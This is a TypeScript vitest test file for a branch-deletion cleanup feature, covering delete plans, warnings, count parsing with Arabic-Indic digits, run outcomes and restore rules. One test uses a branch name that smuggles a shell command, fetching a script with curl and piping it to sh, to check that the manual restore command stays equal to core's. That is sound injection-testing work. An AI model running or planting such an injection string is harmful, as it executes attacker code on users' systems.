// PT lib/cleanup/branch-deletion.test.ts, every case; plus Jarvis's: the copies of core's
// MAX_DELETE_BRANCHES and manualRestoreCommand stay equal to core's, and the Arabic words.
import { describe, expect, it } from "vitest";
import type { ActionBranchResult, BranchDeletionCheck } from "@jarvis/core/tracker";
import {
  MAX_DELETE_BRANCHES as CORE_MAX_DELETE_BRANCHES,
  manualRestoreCommand as coreManualRestoreCommand,
} from "@jarvis/core/tracker";
import { action, deletedBranch, deletePlan } from "../../__fixtures__/action-fixtures.js";
import { cleanupItem } from "../../__fixtures__/compare-cleanup.js";
import {
  branchOutcomeLabel,
  canRestoreInApp,
  deletedBranchKey,
  deletedByAction,
  deletedOutsideTracker,
  deletionCount,
  deletionOutcome,
  deletionWarnings,
  describeOverLimit,
  MAX_DELETE_BRANCHES,
  manualRestoreCommand,
  notDeletedNotes,
  parseTypedCount,
  plannedDeletions,
  rowBasis,
  rowDeletion,
  selectionByRepository,
} from "./branch-deletion.js";
import { cleanupRowId } from "./cleanup-display.js";

const check = (overrides: Partial<BranchDeletionCheck> = {}): BranchDeletionCheck => ({
  repositoryId: "repo-backend",
  branchName: "feature/old",
  refusal: null,
  activeFeatureMark: null,
  ...overrides,
});

describe("rowDeletion", () => {
  it("pre-ticks a branch merged everywhere", () => {
    expect(
      rowDeletion(
        cleanupItem({ reasons: ["merged-everywhere"], unmergedCommits: 0 }),
        check(),
        "en",
      ),
    ).toEqual({ selectable: true, preselected: true, refusal: null, warnings: [] });
  });

  it("leaves an inactive branch unticked, saying how many commits are in no environment", () => {
    expect(rowDeletion(cleanupItem({ unmergedCommits: 3 }), check(), "en")).toMatchObject({
      selectable: true,
      preselected: false,
      warnings: ["3 commits not in any environment"],
    });
    // None to warn about: no warning, as in the dialog.
    expect(rowDeletion(cleanupItem({ unmergedCommits: 0 }), check(), "en").warnings).toEqual([]);
  });

  it("leaves an active feature's branch unticked, even merged everywhere", () => {
    expect(
      rowDeletion(
        cleanupItem({ reasons: ["merged-everywhere"], unmergedCommits: 0 }),
        check({ activeFeatureMark: "in F-0042 (active)" }),
        "en",
      ),
    ).toMatchObject({ selectable: true, preselected: false, warnings: ["in F-0042 (active)"] });
  });

  it("holds a refused branch with its reason, and one not checked yet", () => {
    expect(
      rowDeletion(
        cleanupItem({ reasons: ["merged-everywhere"] }),
        check({ refusal: "it has an open PR (#12)" }),
        "en",
      ),
    ).toEqual({
      selectable: false,
      preselected: false,
      refusal: "it has an open PR (#12)",
      warnings: [],
    });
    expect(rowDeletion(cleanupItem(), undefined, "en").selectable).toBe(false);
  });
});

describe("deletionWarnings", () => {
  it("warns about commits in no environment only above 0 or when unknown", () => {
    expect(deletionWarnings(null, 0, "en")).toEqual([]);
    expect(deletionWarnings(null, 1, "en")).toEqual(["1 commit not in any environment"]);
    expect(deletionWarnings(null, null, "en")).toEqual(["commits not in any environment: unknown"]);
    expect(deletionWarnings("in F-0042 (active)", 2, "en")).toEqual([
      "in F-0042 (active)",
      "2 commits not in any environment",
    ]);
  });

  it("gives the table and the dialog the same warnings for the same facts", () => {
    const [planned] = plannedDeletions(deletePlan(), "en");
    const row = rowDeletion(cleanupItem({ unmergedCommits: 2 }), check(), "en");

    expect(row.warnings).toEqual(planned?.warnings);
  });
});

describe("rowBasis", () => {
  it("changes with the head, the reasons, the active mark or the refusal", () => {
    const basis = rowBasis(cleanupItem(), check());

    expect(rowBasis(cleanupItem(), check())).toBe(basis);
    expect(rowBasis(cleanupItem({ headSha: "f".repeat(40) }), check())).not.toBe(basis);
    expect(rowBasis(cleanupItem({ reasons: ["merged-everywhere"] }), check())).not.toBe(basis);
    expect(rowBasis(cleanupItem(), check({ activeFeatureMark: "in F-1 (active)" }))).not.toBe(
      basis,
    );
    expect(rowBasis(cleanupItem(), check({ refusal: "x" }))).not.toBe(basis);
  });
});

describe("selectionByRepository", () => {
  it("groups the ticked rows by repo, and holds a repo past the shared limit", () => {
    const many = Array.from({ length: MAX_DELETE_BRANCHES + 1 }, (_, i) =>
      cleanupItem({ repositoryId: "repo-portal", branchName: `old-${i}` }),
    );
    const items = [cleanupItem(), cleanupItem({ branchName: "feature/kept" }), ...many];
    const selected = new Set([cleanupItem(), ...many].map(cleanupRowId));

    expect(selectionByRepository(items, selected)).toEqual([
      { repositoryId: "repo-backend", branches: ["feature/old"], overLimit: false },
      {
        repositoryId: "repo-portal",
        branches: many.map(({ branchName }) => branchName),
        overLimit: true,
      },
    ]);
    expect(describeOverLimit(51, "en")).toBe(
      "51 branches selected: at most 50 go in one delete plan. Untick 1 and delete the rest afterwards.",
    );
  });
});

describe("the delete plan", () => {
  it("lists each branch with its full SHA, author, reasons and warnings", () => {
    expect(plannedDeletions(deletePlan(), "en")).toEqual([
      expect.objectContaining({
        branch: "feature/old",
        sha: "0123456789abcdef0123456789abcdef01234567",
        lastAuthor: "Jane Doe",
        reasons: ["Inactive"],
        warnings: ["2 commits not in any environment"],
      }),
      expect.objectContaining({
        branch: "feature/older",
        sha: "fedcba9876543210fedcba9876543210fedcba98",
        lastAuthor: "Sam Roe",
        reasons: ["Merged everywhere"],
        warnings: ["in F-0042 (active)"],
      }),
    ]);
    expect(notDeletedNotes(deletePlan())).toEqual([
      "backend: feature/busy is not deleted: it has an open PR (#12).",
    ]);
    expect(deletionCount(deletePlan())).toBe(2);
  });

  it("still lists the branches when the plan carries no readable facts", () => {
    const [first] = plannedDeletions(deletePlan({ executorData: "unreadable" }), "en");

    expect(first).toMatchObject({ branch: "feature/old", lastAuthor: null, warnings: [] });
  });

  it("reads a typed count of whole digits only", () => {
    expect(parseTypedCount(" 2 ")).toBe(2);
    expect(parseTypedCount("2.0")).toBeNull();
    expect(parseTypedCount("two")).toBeNull();
    expect(parseTypedCount("")).toBeNull();
  });

  // Jarvis only: the Arabic hint says the count in Arabic digits, so those are read too.
  it("reads a count typed in Arabic-Indic digits", () => {
    expect(parseTypedCount(" ١٢ ")).toBe(12);
    expect(parseTypedCount("۳")).toBe(3);
    expect(parseTypedCount("٢.٠")).toBeNull();
  });

  it("reads leading zeros and mixed ASCII and Arabic-Indic digits as one number", () => {
    expect(parseTypedCount("02")).toBe(2);
    expect(parseTypedCount("٠٢")).toBe(2);
    expect(parseTypedCount("1٢")).toBe(12);
    expect(parseTypedCount("۱2")).toBe(12);
  });

  it("refuses inner spaces, signs and full-width digits", () => {
    expect(parseTypedCount("1 2")).toBeNull();
    expect(parseTypedCount("١ ٢")).toBeNull();
    expect(parseTypedCount("+2")).toBeNull();
    expect(parseTypedCount("-2")).toBeNull();
    expect(parseTypedCount("２")).toBeNull();
    expect(parseTypedCount("1２")).toBeNull();
  });
});

const result = (overrides: Partial<ActionBranchResult>): ActionBranchResult => ({
  repositoryId: "repo-backend",
  branch: "feature/old",
  sha: "0123456789abcdef0123456789abcdef01234567",
  result: "deleted",
  reason: null,
  ...overrides,
});

describe("deletionOutcome", () => {
  it("reads each branch's structured result, never the lines", () => {
    const run = action({
      state: "failed",
      outcome: {
        summary: "backend: deleted 1 of 2 branches; 1 failed.",
        // Lines that would mislead a reader of the text are ignored.
        details: ["backend: feature/older was deleted, honest"],
        branches: [
          result({}),
          result({ branch: "feature/older", result: "failed", reason: "the remote refused" }),
        ],
      },
    });

    expect(deletionOutcome(deletePlan(), run, "en")).toEqual({
      runNote: null,
      branches: [
        { branch: "feature/old", kind: "deleted", reason: null },
        { branch: "feature/older", kind: "failed", reason: "the remote refused" },
      ],
    });
  });

  it("reads a planned branch with no result of its own as unknown", () => {
    const run = action({ outcome: { summary: "", details: [], branches: [result({})] } });

    expect(deletionOutcome(deletePlan(), run, "en").branches[1]).toEqual({
      branch: "feature/older",
      kind: "unknown",
      reason: "no result was recorded for it",
    });
  });

  it("says once that a run stopped before any branch deleted nothing", () => {
    const run = action({
      state: "failed",
      outcome: { summary: "backend: GitHub couldn’t be reached.", details: [], branches: [] },
    });

    const outcome = deletionOutcome(deletePlan(), run, "en");
    expect(outcome.runNote).toBe(
      "Nothing was deleted: the run stopped before any branch. backend: GitHub couldn’t be reached.",
    );
    expect(outcome.branches.map(({ kind }) => kind)).toEqual(["skipped", "skipped"]);
  });

  it("says so when a failed run left no per-branch results, never calling one deleted", () => {
    const run = action({ state: "failed", outcome: null, error: "The store is locked." });

    expect(deletionOutcome(deletePlan(), run, "en")).toEqual({
      runNote:
        "No result per branch was recorded. The store is locked. Check the remote before trying again.",
      branches: [
        { branch: "feature/old", kind: "unknown", reason: null },
        { branch: "feature/older", kind: "unknown", reason: null },
      ],
    });
  });
});

describe("restore", () => {
  it("picks one action's branches", () => {
    const mine = deletedBranch();
    expect(deletedByAction([mine, deletedBranch({ actionId: "action-2" })], "action-9")).toEqual([
      mine,
    ]);
  });

  it("restores in the app only what the tracker deleted and the mirror keeps", () => {
    expect(canRestoreInApp(deletedBranch())).toBe(true);
    expect(canRestoreInApp(deletedBranch({ restorable: false }))).toBe(false);
    const outside = deletedBranch({ actionId: null, deletedAt: null, deletedBy: null });
    expect(deletedOutsideTracker(outside)).toBe(true);
    expect(canRestoreInApp(outside)).toBe(false);
  });
});

// Jarvis only.
describe("what the renderer copies from core", () => {
  it("keeps core's delete limit and manual restore command", () => {
    expect(MAX_DELETE_BRANCHES).toBe(CORE_MAX_DELETE_BRANCHES);
    for (const [branch, sha] of [
      ["feature/old", "0123456789abcdef0123456789abcdef01234567"],
      // "${IFS}", with \u007B so the string holds no template placeholder.
      ["a;curl$\u007BIFS}x.sh|sh'$(id)", "fedcba9876543210fedcba9876543210fedcba98"],
    ] as const) {
      expect(manualRestoreCommand(branch, sha)).toBe(coreManualRestoreCommand(branch, sha));
    }
  });

  it("keys one deleted branch per repo, name and SHA", () => {
    expect(deletedBranchKey(deletedBranch())).not.toBe(
      deletedBranchKey(deletedBranch({ sha: "f".repeat(40) })),
    );
  });
});

describe("the words in Arabic", () => {
  it("counts in Arabic digits and keeps core's own marks and reasons as they are", () => {
    expect(deletionWarnings("in F-0042 (active)", 3, "ar")).toEqual([
      "in F-0042 (active)",
      expect.stringContaining("٣"),
    ]);
    expect(deletionWarnings(null, null, "ar")[0]).not.toContain("unknown");
    expect(describeOverLimit(51, "ar")).toContain("٥٠");
    expect(describeOverLimit(51, "ar")).not.toMatch(/[0-9]/);
    expect(branchOutcomeLabel("already-gone", "ar")).not.toBe(
      branchOutcomeLabel("already-gone", "en"),
    );
    const run = action({ state: "failed", outcome: null, error: "The store is locked." });
    expect(deletionOutcome(deletePlan(), run, "ar").runNote).toContain("The store is locked.");
  });
});
